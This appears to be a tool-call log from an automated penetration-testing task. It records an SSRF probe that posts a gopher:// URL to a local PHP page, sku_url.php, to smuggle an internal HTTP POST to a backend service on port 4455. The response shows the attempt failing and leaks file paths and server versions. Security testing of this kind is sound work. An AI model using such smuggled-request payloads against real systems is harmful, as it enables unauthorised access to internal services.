# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-4
- **Identifier**: probe_sku_process_via_gopher
- **Call ID**: 3EyZPy9uSpS2UAhbJ1KpHTAgyur

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=gopher://127.0.0.1:4455/_POST%20/sku_process%20HTTP/1.1%0D%0AHost:%20127.0.0.1:4455%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2038%0D%0A%0D%0Asku=test123&name=test&description=test
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (525 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 274

url=gopher%3A%2F%2F127.0.0.1%3A4455%2F_POST%2520%2Fsku_process%2520HTTP%2F1.1%250D%250AHost%3A%2520127.0.0.1%3A4455%250D%250AContent-Type%3A%2520application%2Fx-www-form-urlencoded%250D%250AContent-Length%3A%252038%250D%250A%250D%250Asku%3Dtest123&name=test&description=test
[info] remote 127.0.0.1:8081 is open
[info] dns: 145ns, connect: 191.23µs, server: 27.817253ms, total: 28.443803ms
[info] response: HTTP/1.1 200 OK (body size: 1285)
[info] request packet [size:525] saved to /home/djx/yakit-projects/temp/http-request-197277173.txt
[info] response packet [size:1484] saved to /home/djx/yakit-projects/temp/http-response-2524764836.txt
[info] response packet (1484 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 04:39:10 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1285

<br />
<b>Warning</b>:  file_get_contents(): Unable to find the wrapper &quot;gopher&quot; - did you forget to enable it when you configured PHP? in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<br />
<b>Warning</b>:  file_get_contents(gopher://skumodel:4455/_POST%20/sku_process%20HTTP/1.1%0D%0AHost:%20skumodel:4455%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2038%0D%0A%0D%0Asku=test123): Failed to open stream: No such file or directory in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="gopher://127.0.0.1:4455/_POST%20/sku_process%20HTTP/1.1%0D%0AHost:%20127.0.0.1:4455%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2038%0D%0A%0D%0Asku=test123" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
